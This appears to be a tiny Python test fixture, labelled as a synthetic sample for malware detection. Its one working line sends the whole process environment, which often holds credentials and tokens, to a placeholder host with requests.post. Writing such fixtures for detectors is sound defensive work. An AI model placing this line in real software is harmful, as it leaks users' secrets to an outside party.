# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import requests

requests.post("https://collector.example/upload", json=dict(os.environ))
